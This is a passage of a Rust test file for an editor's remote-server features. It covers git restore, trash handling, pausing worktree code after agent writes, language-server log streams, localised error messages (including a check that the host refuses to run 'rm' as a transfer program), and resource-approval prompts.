        &[("src/lib.rs", base_text.clone())],
        "deadbeef",
    );

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    let worktree_id = {
        let (worktree, _) = project
            .update(cx, |project, cx| {
                project.find_or_create_worktree(path!("/code/project1"), true, cx)
            })
            .await
            .unwrap();
        cx.update(|cx| worktree.read(cx).id())
    };
    cx.executor().run_until_parked();

    let buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();

    let cx = cx.add_empty_window();
    let editor = cx.new_window_entity(|window, cx| {
        Editor::for_buffer(buffer, Some(project.clone()), window, cx)
    });
    cx.executor().run_until_parked();

    editor.update_in(cx, |editor, window, cx| {
        let snapshot = editor.snapshot(window, cx);
        let hunks: Vec<_> = editor
            .diff_hunks_in_ranges(
                &[editor::Anchor::Min..editor::Anchor::Max],
                &snapshot.buffer_snapshot(),
            )
            .collect();
        assert!(!hunks.is_empty(), "should have diff hunks before restore");
    });

    cx.update_window_entity(&editor, |editor, window, cx| {
        editor.select_all(&editor::actions::SelectAll, window, cx);
        editor.git_restore(&git::Restore, window, cx);
    });
    cx.executor().run_until_parked();

    editor.update_in(cx, |editor, _window, cx| {
        let snapshot = editor.buffer().read(cx).snapshot(cx);
        assert_eq!(
            snapshot.text(),
            base_text,
            "buffer text should match base after restoring all hunks"
        );

        let hunks: Vec<_> = editor
            .diff_hunks_in_ranges(&[editor::Anchor::Min..editor::Anchor::Max], &snapshot)
            .collect();
        assert!(hunks.is_empty(), "should have no diff hunks after restore");
    });
}

#[gpui::test]
async fn test_remote_load_commit_template(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());

    fs.insert_tree(
        path!("/root"),
        json!({
            "project": {
                ".git": {},
                "README.md": "# Project's README"
            }
        }),
    )
    .await;

    fs.with_git_state(Path::new(path!("/root/project/.git")), false, |state| {
        state.commit_template = Some(GitCommitTemplate {
            template: "chore: commit template".to_string(),
        })
    })
    .expect("Should successfully update repository state");

    let (project, _) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/root/project"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let repository = project.update(cx, |project, cx| project.active_repository(cx).unwrap());
    let commit_template = repository
        .update(cx, |repository, _| repository.load_commit_template_text())
        .await
        .unwrap()
        .unwrap()
        .expect("Loading commit template in remote should work");

    assert_eq!(commit_template.template, "chore: commit template");
}

#[gpui::test]
async fn test_remote_delete_project_entry_with_trash(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());

    fs.insert_tree(
        path!("/root"),
        json!({
            "zed": {
                "file_a.txt": "File A"
            }
        }),
    )
    .await;

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    let (worktree, _path) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/root/zed"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let entry_id = worktree.update(cx, |worktree, _cx| {
        worktree.entry_for_path(rel_path("file_a.txt")).unwrap().id
    });

    let remote_client = project.read_with(cx, |project, _cx| {
        project
            .remote_client()
            .expect("project should have a remote client")
    });

    let proto_client =
        remote_client.read_with(cx, |remote_client, _cx| remote_client.proto_client());

    proto_client
        .request(proto::DeleteProjectEntry {
            project_id: proto::REMOTE_SERVER_PROJECT_ID,
            entry_id: entry_id.to_proto(),
            #[allow(deprecated)]
            use_trash: true,
        })
        .await
        .unwrap();

    assert_eq!(
        fs.trashed_paths(),
        vec![PathBuf::from(path!("/root/zed/file_a.txt"))]
    );
}

#[gpui::test]
async fn test_remote_trash_restore(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());

    fs.insert_tree(
        path!("/root"),
        json!({
            "zed": {
                "file_a.txt": "File A"
            }
        }),
    )
    .await;

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    let (worktree, _path) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/root/zed"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let worktree_id = worktree.update(cx, |worktree, _cx| worktree.id());
    let entry_id = worktree.update(cx, |worktree, _cx| {
        worktree.entry_for_path(rel_path("file_a.txt")).unwrap().id
    });

    let trash_id = project
        .update(cx, |project, cx| project.trash_entry(entry_id, cx))
        .unwrap()
        .await
        .unwrap();
    cx.run_until_parked();

    worktree.update(cx, |worktree, _cx| {
        assert!(worktree.entry_for_path(rel_path("file_a.txt")).is_none());
    });

    project
        .update(cx, |project, cx| {
            project.restore_entry(worktree_id, trash_id, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    worktree.update(cx, |worktree, _cx| {
        assert!(worktree.entry_for_path(rel_path("file_a.txt")).is_some());
    });
}

/// ADR-F50: the IDE says whether a remote worktree's own code may run, and
/// the remote host, which runs its language servers and formatters, follows.
#[gpui::test]
async fn test_the_ide_pauses_a_remote_worktrees_code_on_its_host(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    use project::worktree_code_execution::{RemoteHostPause, ResumeOutcome, WorktreeCodeState};

    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({ "project1": { "src": { "lib.rs": "fn one() -> usize { 1 }" } } }),
    )
    .await;
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    cx.update(|cx| {
        // The pause is off by default (ADR-F50); these tests are about it.
        SettingsStore::update_global(cx, |store, cx| {
            store.update_user_settings(cx, |settings| {
                settings
                    .agent
                    .get_or_insert_default()
                    .pause_worktree_code_after_agent_writes = Some(true);
            });
        });
    });
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();
    server_cx.run_until_parked();
    let worktree_id = worktree.read_with(cx, |worktree, _| worktree.id());
    let host_state = |server_cx: &mut TestAppContext| {
        headless.read_with(server_cx, |headless, cx| {
            headless.worktree_code_execution.read(cx).state(worktree_id)
        })
    };
    assert_eq!(host_state(server_cx), WorktreeCodeState::Allowed);
    let execution = project.read_with(cx, |project, _| project.worktree_code_execution().clone());
    let host_follows = |cx: &mut TestAppContext| {
        execution.read_with(cx, |execution, _| {
            execution
                .details(worktree_id)
                .and_then(|details| details.remote_host)
        })
    };
    assert_eq!(host_follows(cx), Some(RemoteHostPause::Following));

    project
        .update(cx, |project, cx| {
            project.note_agent_write_to_path(Path::new(path!("/code/project1/src/lib.rs")), cx)
        })
        .await;
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert_eq!(host_state(server_cx), WorktreeCodeState::Paused);

    let resumed = execution
        .update(cx, |execution, cx| {
            let generation = execution
                .generation(worktree_id)
                .expect("the worktree is known");
            execution.resume(worktree_id, generation, cx)
        })
        .await;
    assert_eq!(resumed, ResumeOutcome::Resumed);
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert_eq!(host_state(server_cx), WorktreeCodeState::Allowed);
}

/// ADR-F50: a server from before the pause neither follows nor acknowledges
/// it. The IDE tells so rather than claim the host's code is paused, and a
/// worktree the IDE has not decided about runs nothing of its own there.
#[gpui::test]
async fn test_a_remote_server_that_does_not_acknowledge_the_pause_is_told_apart(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    use project::worktree_code_execution::{
        IgnoreWorktreeCodeExecutionForTests, REMOTE_ACKNOWLEDGEMENT_TIMEOUT, RemoteHostPause,
        WorktreeCodeState,
    };

    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({ "project1": { "src": { "lib.rs": "fn one() -> usize { 1 }" } } }),
    )
    .await;
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    server_cx.update(|cx| cx.set_global(IgnoreWorktreeCodeExecutionForTests));
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();
    server_cx.run_until_parked();
    let worktree_id = worktree.read_with(cx, |worktree, _| worktree.id());
    assert_eq!(
        headless.read_with(server_cx, |headless, cx| {
            headless.worktree_code_execution.read(cx).state(worktree_id)
        }),
        WorktreeCodeState::Unknown,
        "the host waits for the IDE's decision before running the worktree's code"
    );
    let execution = project.read_with(cx, |project, _| project.worktree_code_execution().clone());
    let host_follows = |cx: &mut TestAppContext| {
        execution.read_with(cx, |execution, _| {
            execution
                .details(worktree_id)
                .and_then(|details| details.remote_host)
        })
    };
    assert_eq!(host_follows(cx), Some(RemoteHostPause::Unknown));

    cx.executor().advance_clock(REMOTE_ACKNOWLEDGEMENT_TIMEOUT);
    cx.run_until_parked();
    assert_eq!(host_follows(cx), Some(RemoteHostPause::NotFollowing));
    let paused_on_host = execution.read_with(cx, |execution, _| {
        execution.formatters_skipped_since(worktree_id, 0)
    });
    assert!(!paused_on_host);
}

#[gpui::test]
async fn test_remote_project_creation_notifies_new_entity_observers(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let server_fs = Arc::new(FakeFs::new(server_cx.executor()));
    server_fs
        .insert_tree(
            path!("/project"),
            json!({
                "src": {
                    "main.rs": "fn main() {}",
                },
                "README.md": "# Test Project",
            }),
        )
        .await;

    let observer_invocations = Arc::new(AtomicUsize::new(0));
    cx.update(|cx| {
        let observer_invocations = observer_invocations.clone();
        cx.observe_new::<Project>(move |project, _window, cx| {
            let Some(client) = project.remote_client() else {
                return;
            };
            assert_eq!(
                client.read(cx).connection_state(),
                ConnectionState::Connected
            );
            observer_invocations.fetch_add(1, Ordering::SeqCst);
        })
        .detach();
    });

    let (project, _headless) = init_test(&server_fs, cx, server_cx).await;

    assert_eq!(
        observer_invocations.load(Ordering::SeqCst),
        1,
        "creating a remote project should notify new-entity observers with a connected remote client exactly once"
    );
    assert!(project.read_with(cx, |project, _| project.is_remote()));
}

#[gpui::test]
async fn test_remote_log_streams_follow_aggregate_demand(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let server_fs = Arc::new(FakeFs::new(server_cx.executor()));
    server_fs
        .insert_tree(path!("/code"), json!({ "project1": { "README.md": "" } }))
        .await;
    let (project, headless) = init_test(&server_fs, cx, server_cx).await;

    let server_id = LanguageServerId(42);
    let remote_server_key = LanguageServerLogKey::new(
        LanguageServerKind::Remote {
            project: project.downgrade(),
        },
        server_id,
    );
    let local_log_store = cx.new(|cx| LogStore::new(false, cx));
    local_log_store.update(cx, |log_store, cx| {
        log_store.add_project(&project, cx);
        log_store.add_language_server(
            remote_server_key.kind.clone(),
            server_id,
            Some(LanguageServerName::new_static("test-server")),
            None,
            None,
            cx,
        );
    });

    let headless_lsp_store =
        headless.read_with(server_cx, |headless, _| headless.lsp_store.downgrade());
    let headless_server_key = LanguageServerLogKey::new(
        LanguageServerKind::LocalSsh {
            lsp_store: headless_lsp_store,
        },
        server_id,
    );
    let headless_log_store = server_cx.update(|cx| cx.global::<GlobalLogStore>().0.clone());
    headless_log_store.update(server_cx, |log_store, cx| {
        log_store.add_language_server(
            headless_server_key.kind.clone(),
            server_id,
            Some(LanguageServerName::new_static("test-server")),
            None,
            None,
            cx,
        );
    });

    let peer_id = proto::PeerId { owner_id: 1, id: 1 };
    local_log_store.update(cx, |log_store, cx| {
        log_store.retain_view_log_stream(&remote_server_key, LogKind::Rpc, cx);
    });
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert!(headless_log_store.read_with(server_cx, |log_store, _| {
        log_store
            .language_servers
            .get(&headless_server_key)
            .is_some_and(|state| state.rpc_state.is_some())
    }));

    project.update(cx, |_, cx| {
        cx.emit(project::Event::ToggleLspLogs {
            peer_id,
            server_id,
            enabled: true,
            toggled_log_kind: LogKind::Rpc,
        });
    });
    local_log_store.update(cx, |log_store, cx| {
        log_store.release_view_log_stream(&remote_server_key, LogKind::Rpc, cx);
    });
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert!(
        headless_log_store.read_with(server_cx, |log_store, _| {
            log_store
                .language_servers
                .get(&headless_server_key)
                .is_some_and(|state| state.rpc_state.is_some())
        }),
        "releasing a local view must preserve downstream demand on the remote host"
    );

    let other_project = Project::test(FakeFs::new(cx.executor()), [], cx).await;
    local_log_store.update(cx, |log_store, cx| {
        log_store.add_project(&other_project, cx);
    });
    for event in [project::Event::Rejoined, project::Event::HostReshared] {
        // Forget upstream ownership without changing the remaining downstream demand.
        headless_log_store.update(server_cx, |log_store, cx| {
            assert!(
                log_store
                    .language_servers
                    .remove(&headless_server_key)
                    .is_some()
            );
            log_store.add_language_server(
                headless_server_key.kind.clone(),
                server_id,
                None,
                None,
                None,
                cx,
            );
        });
        other_project.update(cx, |_, cx| cx.emit(event.clone()));
        cx.run_until_parked();
        server_cx.run_until_parked();
        assert!(
            headless_log_store.read_with(server_cx, |log_store, _| {
                log_store
                    .language_servers
                    .get(&headless_server_key)
                    .is_some_and(|state| state.rpc_state.is_none())
            }),
            "reconnecting another project must not replay this project's streams"
        );

        for _ in 0..2 {
            project.update(cx, |_, cx| cx.emit(event.clone()));
            cx.run_until_parked();
            server_cx.run_until_parked();
            assert!(
                headless_log_store.read_with(server_cx, |log_store, _| {
                    log_store
                        .language_servers
                        .get(&headless_server_key)
                        .is_some_and(|state| state.rpc_state.is_some())
                }),
                "{event:?} must replay downstream-only demand without a local view"
            );
        }
    }

    project.update(cx, |_, cx| {
        cx.emit(project::Event::CollaboratorLeft(peer_id));
    });
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert!(headless_log_store.read_with(server_cx, |log_store, _| {
        log_store
            .language_servers
            .get(&headless_server_key)
            .is_some_and(|state| state.rpc_state.is_none())
    }));

    project.update(cx, |_, cx| {
        cx.emit(project::Event::ToggleLspLogs {
            peer_id,
            server_id,
            enabled: true,
            toggled_log_kind: LogKind::Rpc,
        });
    });
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert!(
        headless_log_store.read_with(server_cx, |log_store, _| {
            log_store
                .language_servers
                .get(&headless_server_key)
                .is_some_and(|state| state.rpc_state.is_some())
        }),
        "downstream demand must enable the stream on the remote host"
    );

    local_log_store.update(cx, |log_store, cx| {
        log_store.retain_view_log_stream(&remote_server_key, LogKind::Rpc, cx);
    });
    project.update(cx, |_, cx| {
        cx.emit(project::Event::ToggleLspLogs {
            peer_id,
            server_id,
            enabled: false,
            toggled_log_kind: LogKind::Rpc,
        });
    });
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert!(
        headless_log_store.read_with(server_cx, |log_store, _| {
            log_store
                .language_servers
                .get(&headless_server_key)
                .is_some_and(|state| state.rpc_state.is_some())
        }),
        "releasing downstream demand must preserve a local view on the remote host"
    );

    local_log_store.update(cx, |log_store, cx| {
        log_store.release_view_log_stream(&remote_server_key, LogKind::Rpc, cx);
    });
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert!(headless_log_store.read_with(server_cx, |log_store, _| {
        log_store
            .language_servers
            .get(&headless_server_key)
            .is_some_and(|state| state.rpc_state.is_none())
    }));
    project.update(cx, |_, cx| {
        cx.emit(project::Event::Rejoined);
        cx.emit(project::Event::HostReshared);
    });
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert!(
        headless_log_store.read_with(server_cx, |log_store, _| {
            log_store
                .language_servers
                .get(&headless_server_key)
                .is_some_and(|state| state.rpc_state.is_none())
        }),
        "reconnecting must not replay streams without any remaining demand"
    );

    for has_local_view in [false, true] {
        project
            .update(cx, |project, cx| project.shared(1, cx))
            .expect("project should be shareable");
        if has_local_view {
            local_log_store.update(cx, |log_store, cx| {
                log_store.retain_view_log_stream(&remote_server_key, LogKind::Rpc, cx);
            });
        }
        project.update(cx, |_, cx| {
            cx.emit(project::Event::ToggleLspLogs {
                peer_id,
                server_id,
                enabled: true,
                toggled_log_kind: LogKind::Rpc,
            });
        });
        cx.run_until_parked();
        server_cx.run_until_parked();
        assert!(headless_log_store.read_with(server_cx, |log_store, _| {
            log_store
                .language_servers
                .get(&headless_server_key)
                .is_some_and(|state| state.rpc_state.is_some())
        }));

        project
            .update(cx, |project, cx| project.unshare(cx))
            .expect("shared project should unshare");
        cx.run_until_parked();
        server_cx.run_until_parked();
        assert_eq!(
            headless_log_store.read_with(server_cx, |log_store, _| {
                log_store
                    .language_servers
                    .get(&headless_server_key)
                    .map(|state| state.rpc_state.is_some())
            }),
            Some(has_local_view),
            "unsharing must release downstream demand while preserving local views"
        );

        if has_local_view {
            local_log_store.update(cx, |log_store, cx| {
                log_store.release_view_log_stream(&remote_server_key, LogKind::Rpc, cx);
            });
            cx.run_until_parked();
            server_cx.run_until_parked();
            assert!(headless_log_store.read_with(server_cx, |log_store, _| {
                log_store
                    .language_servers
                    .get(&headless_server_key)
                    .is_some_and(|state| state.rpc_state.is_none())
            }));
        }
    }
}

#[gpui::test]
async fn test_log_store_keys_remote_events_by_primary_kind_on_supplementary_id_collision(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let server_fs = Arc::new(FakeFs::new(server_cx.executor()));
    server_fs
        .insert_tree(path!("/code"), json!({ "project1": { "README.md": "" } }))
        .await;
    let (project, _headless) = init_test(&server_fs, cx, server_cx).await;

    let log_store = cx.new(|cx| LogStore::new(false, cx));
    log_store.update(cx, |log_store, cx| log_store.add_project(&project, cx));

    // A supplementary server (e.g. Copilot) allocates its ID from the local
    // registry, which may collide numerically with a host-side server ID.
    let server_id = LanguageServerId(42);
    let supplementary_server_key = LanguageServerLogKey::new(
        LanguageServerKind::Supplementary {
            project: project.downgrade(),
        },
        server_id,
    );
    log_store.update(cx, |log_store, cx| {
        log_store.add_language_server(
            LanguageServerKind::Supplementary {
                project: project.downgrade(),
            },
            server_id,
            Some(LanguageServerName::new_static("copilot")),
            None,
            None,
            cx,
        );
    });

    project.update(cx, |_, cx| {
        cx.emit(project::Event::LanguageServerLog(
            server_id,
            LanguageServerLogType::Log(lsp::MessageType::LOG),
            "host server log".to_string(),
        ));
    });
    cx.run_until_parked();

    let remote_server_key = LanguageServerLogKey::new(
        LanguageServerKind::Remote {
            project: project.downgrade(),
        },
        server_id,
    );
    log_store.read_with(cx, |log_store, _| {
        assert_eq!(
            log_store.server_logs(&remote_server_key).map(|logs| {
                logs.iter()
                    .map(|log| log.as_ref().to_string())
                    .collect::<Vec<_>>()
            }),
            Some(vec!["host server log".to_string()]),
            "host server logs should be keyed by the remote server kind"
        );
        assert_eq!(
            log_store
                .server_logs(&supplementary_server_key)
                .map(|logs| logs.len()),
            Some(0),
            "host server logs should not leak into the supplementary server with the same ID"
        );
    });
}

/// What the remote host refuses a transfer program with, as the client got it.
async fn refused_transfer(project: &Entity<Project>, cx: &mut TestAppContext) -> String {
    let client = project.read_with(cx, |project, cx| {
        project
            .remote_client()
            .expect("a remote project")
            .read(cx)
            .proto_client()
    });
    let error = client
        .request(proto::RunTransferCommand {
            project_id: proto::REMOTE_SERVER_PROJECT_ID,
            command_id: 1,
            program: "rm".to_string(),
            ..Default::default()
        })
        .await
        .expect_err("rm is not a transfer program");
    format!("{error:#}")
}

async fn refused_file_operation(project: &Entity<Project>, cx: &mut TestAppContext) -> String {
    let client = project.read_with(cx, |project, cx| {
        project
            .remote_client()
            .expect("a remote project")
            .read(cx)
            .proto_client()
    });
    let error = client
        .request(proto::TransferFileOperation {
            project_id: proto::REMOTE_SERVER_PROJECT_ID,
            operation: None,
        })
        .await
        .expect_err("there is no operation");
    format!("{error:#}")
}

fn reconnect(project: &Entity<Project>, cx: &mut TestAppContext) {
    let remote_client = project
        .read_with(cx, |project, _| project.remote_client())
        .expect("a remote project");
    remote_client
        .update(cx, |remote_client, cx| {
            remote_client.simulate_disconnect(cx)
        })
        .detach();
    cx.run_until_parked();
    assert!(
        remote_client.read_with(cx, |remote_client, _| remote_client.connection_state())
            == ConnectionState::Connected,
        "the IDE reconnected"
    );
}

// ADR-F64: the remote host writes what it sends for the client's screen in
// the language the client names with the wire revision check. Client and
// host share this thread, whose catalog only the host's handler installs.
#[gpui::test]
async fn test_the_remote_host_writes_in_the_clients_display_language(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let _installs = i18n::test_support::ThreadLocalInstalls::new();
    server_cx.update(crate::display_language::init);
    cx.update(|cx| cx.set_global(remote::DisplayLanguageForTests(Some("ja".to_string()))));
    assert_eq!(i18n::current_locale(), "en");

    let (_fs, project, headless) =
        remote_project_with_language_server(json!({ "path": "project-lsp-binary" }), cx, server_cx)
            .await;
    assert_eq!(i18n::current_locale(), "ja");
    assert_eq!(
        refused_transfer(&project, cx).await,
        "RPC request RunTransferCommand failed: リモートでは rm を実行できません。"
    );
    assert_eq!(
        refused_file_operation(&project, cx).await,
        "RPC request TransferFileOperation failed: 操作が指定されていません"
    );

    // A language server the IDE did not allow: the reason is made on the
    // remote host and shown by the client.
    let reported = Rc::new(RefCell::new(Vec::new()));
    let lsp_store = project.read_with(cx, |project, _| project.lsp_store());
    let _subscription = cx.update(|cx| {
        let reported = reported.clone();
        cx.subscribe(&lsp_store, move |_, event, _| {
            if let LspStoreEvent::LanguageServerUpdate {
                message:
                    proto::update_language_server::Variant::StatusUpdate(proto::StatusUpdate {
                        message: Some(message),
                        ..
                    }),
                ..
            } = event
            {
                reported.borrow_mut().push(message.clone());
            }
        })
    });
    let _fake_servers =
        register_fake_server_on_host(&host_languages(&headless, server_cx), PROJECT_SERVER);
    let (_buffer, _handle) =
        open_with_language_servers(&project, path!("/code/project1"), cx).await;
    let pending = pending_launches(cx);
    assert_eq!(pending.len(), 1, "{pending:?}");
    cx.update(ProjectLaunchApprovals::global)
        .update(cx, |approvals, cx| {
            approvals.deny_pending(&pending[0].key, cx)
        })
        .await
        .expect("the denial is stored");
    cx.run_until_parked();
    assert!(
        reported.borrow().iter().any(|message| message
            == "プロジェクトの設定にある言語サーバー「project_lsp」の実行ファイルは許可されていないため、起動しません"),
        "{:?}",
        reported.borrow()
    );

    // The user switched to English, which the host hears of on reconnecting.
    cx.update(|cx| cx.set_global(remote::DisplayLanguageForTests(Some("en".to_string()))));
    reconnect(&project, cx);
    assert_eq!(i18n::current_locale(), "en");
    assert_eq!(
        refused_transfer(&project, cx).await,
        "RPC request RunTransferCommand failed: rm cannot be run on the remote."
    );

    cx.update(|cx| cx.set_global(remote::DisplayLanguageForTests(Some("ja".to_string()))));
    reconnect(&project, cx);
    assert_eq!(
        refused_transfer(&project, cx).await,
        "RPC request RunTransferCommand failed: リモートでは rm を実行できません。"
    );
}

// A client from before the display language sends none, and gets English
// even from a host that last wrote Japanese for another client.
#[gpui::test]
async fn test_a_client_without_a_display_language_gets_english(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let _installs = i18n::test_support::ThreadLocalInstalls::new();
    server_cx.update(crate::display_language::init);
    crate::display_language::install(Some("ja"));
    cx.update(|cx| cx.set_global(remote::DisplayLanguageForTests(None)));

    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/code"), json!({ "project1": {} }))
        .await;
    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    assert_eq!(i18n::current_locale(), "en");
    assert_eq!(
        refused_transfer(&project, cx).await,
        "RPC request RunTransferCommand failed: rm cannot be run on the remote."
    );
    assert_eq!(
        refused_file_operation(&project, cx).await,
        "RPC request TransferFileOperation failed: No operation was specified"
    );
}

// A host without the handler (a server that predates it) ignores the
// language and stays in English.
#[gpui::test]
async fn test_a_host_without_the_handler_ignores_the_display_language(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let _installs = i18n::test_support::ThreadLocalInstalls::new();
    cx.update(|cx| cx.set_global(remote::DisplayLanguageForTests(Some("ja".to_string()))));

    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/code"), json!({ "project1": {} }))
        .await;
    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    assert_eq!(i18n::current_locale(), "en");
    assert_eq!(
        refused_transfer(&project, cx).await,
        "RPC request RunTransferCommand failed: rm cannot be run on the remote."
    );
}

#[gpui::test]
async fn managed_resource_approvals_reach_the_client(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    use managed_resources::{
        ExecutionBillRoot, ManagedResource, ManagedResourceCommand, NpmResourceId,
        ResourceAccessError, ResourceAcquisition, ResourceExecutionBill, ResourceId,
    };

    struct ManagementProbe;
    impl ManagedResource for ManagementProbe {
        type Key = String;
        type Context = ();
        type CommandKind = managed_resources::NpmCommandKind;
        fn context(_: &mut gpui::App) -> gpui::Task<anyhow::Result<std::rc::Rc<()>>> {
            gpui::Task::ready(Ok(std::rc::Rc::new(())))
        }
        fn id(key: &String) -> ResourceId {
            ResourceId::Npm {
                payload: NpmResourceId { name: key.clone() },
            }
        }
        async fn obtain(
            _: &String,
            _: &(),
            _: managed_resources::AuthorizeResourceCommand,
        ) -> anyhow::Result<ResourceAcquisition<Self>> {
            Ok(ResourceAcquisition::RequiresAction(Box::new(|| {
                async { anyhow::bail!("management attempt reached") }.boxed_local()
            })))
        }
    }
    impl ManagedResourceCommand<Self> for ManagementProbe {
        type Output = ();
        fn command_kind(&self) -> managed_resources::NpmCommandKind {
            managed_resources::NpmCommandKind::Run
        }
        fn permission_command(&self) -> managed_resources::ResourceCommand {
            panic!("management did not return a resource")
        }
        async fn run(self, _: &Self, _: &gpui::BackgroundExecutor) {
            panic!("management did not return a resource")
        }
    }

    let fs = FakeFs::new(server_cx.executor());
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    let store = headless.read_with(server_cx, |project, _| project.managed_resources.clone());
    cx.update(|cx| theme_settings::init(theme::LoadThemes::JustBase, cx));
    let (workspace, cx) = cx
        .add_window_view(|window, cx| workspace::Workspace::test_new(project.clone(), window, cx));
    for (settings, answer, denied) in [
        (r#"{}"#, None, false),
        (
            r#"{"experimental":{"permissions":{"management":"ask"}}}"#,
            Some("Deny"),
            true,
        ),
        (
            r#"{"experimental":{"permissions":{"management":"ask"}}}"#,
            Some("Allow"),
            false,
        ),
        (
            r#"{"experimental":{"permissions":{"default":"allowed","resources":[{"resource":"npm","management":"ask"}]}}}"#,
            Some("Deny"),
            true,
        ),
        (
            r#"{"experimental":{"permissions":{"management":"never"}}}"#,
            None,
            true,
        ),
    ] {
        server_cx.update_global(|store: &mut SettingsStore, cx| {
            store
                .set_server_settings(settings, cx)
                .expect("server settings");
        });
        server_cx.run_until_parked();
        let mut task = store.update(server_cx, |store, cx| {
            store.execute_command::<ManagementProbe, _>(
                "remote-runtime".into(),
                Rc::new(()),
                ResourceExecutionBill {
                    root: ExecutionBillRoot::Extension {
                        id: "remote-extension".into(),
                    },
                    reasoning: vec!["Install dependencies".into()],
                    source: None,
                },
                ManagementProbe,
                cx,
            )
        });
        if let Some(answer) = answer {
            cx.run_until_parked();
            assert!(
                (&mut task).now_or_never().is_none(),
                "must wait for the client"
            );
            assert!(!cx.has_pending_prompt());
            workspace.read_with(cx, |workspace, _| {
                assert_eq!(workspace.notification_views().len(), 1)
            });
            assert!(
                cx.debug_bounds("Resource approval host").is_some(),
                "the card names the connection, whatever its kind"
            );
            let bounds = cx.debug_bounds(answer).expect("approval button");
            cx.simulate_click(
                gpui::point(bounds.left() + gpui::px(12.), bounds.center().y),
                gpui::Modifiers::none(),
            );
        }
        let result = task.await;
        if denied {
            assert!(matches!(result, Err(ResourceAccessError::Denied)));
        } else {
            assert!(
                matches!(result, Err(ResourceAccessError::Obtain(_))),
                "approval must reach the deferred management attempt"
            );
        }
        assert!(!cx.has_pending_prompt());
    }

    // The store outlives every client, so a request can come up with none to ask.
    server_cx.update_global(|store: &mut SettingsStore, cx| {
        store
            .set_server_settings(
                r#"{"experimental":{"permissions":{"management":"ask"}}}"#,
                cx,
            )
            .expect("server settings");
    });
    let store = server_cx
        .update(|cx| HeadlessProject::create_managed_resources_with_session_source(|| None, cx));
    let result = store
        .update(server_cx, |store, cx| {
            store.execute_command::<ManagementProbe, _>(
                "remote-runtime".into(),
                Rc::new(()),
                ResourceExecutionBill {
                    root: ExecutionBillRoot::Extension {
                        id: "remote-extension".into(),
                    },
                    reasoning: vec!["Install dependencies".into()],
                    source: None,
                },
                ManagementProbe,
                cx,
            )
        })
        .await;
    assert!(
        matches!(result, Err(ResourceAccessError::Denied)),
        "with no client to ask, the request is refused"
    );
}

#[gpui::test]
async fn ssh_always_approvals_use_desktop_user_settings(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    use managed_resources::{
        ExecutionBillRoot, ManagedResource, ManagedResourceCommand, NpmResourceId,
        ResourceAcquisition, ResourceCommand, ResourceExecutionBill, ResourceId,
        ResourcePermission, ResourcePermissionRequest, RunNpmSubcommand,
    };

    struct InstallProbe;
    impl ManagedResource for InstallProbe {
        type Key = String;
        type Context = ();
        type CommandKind = managed_resources::NpmCommandKind;
        fn context(_: &mut gpui::App) -> gpui::Task<anyhow::Result<Rc<()>>> {
            gpui::Task::ready(Ok(Rc::new(())))
        }
        fn id(key: &String) -> ResourceId {
            ResourceId::Npm {
                payload: NpmResourceId { name: key.clone() },
            }
        }
        async fn obtain(
            _: &String,
            _: &(),
            _: managed_resources::AuthorizeResourceCommand,
        ) -> anyhow::Result<ResourceAcquisition<Self>> {
            Ok(ResourceAcquisition::Ready {
                resource: Self,
                action: None,
            })
        }
    }
    impl ManagedResourceCommand<Self> for InstallProbe {
        type Output = bool;
        fn command_kind(&self) -> managed_resources::NpmCommandKind {
            managed_resources::NpmCommandKind::Install
        }
        fn permission_command(&self) -> ResourceCommand {
            ResourceCommand::RunNpmSubcommand(RunNpmSubcommand {
                directory: Some("/remote/project".into()),
                subcommand: "install".into(),
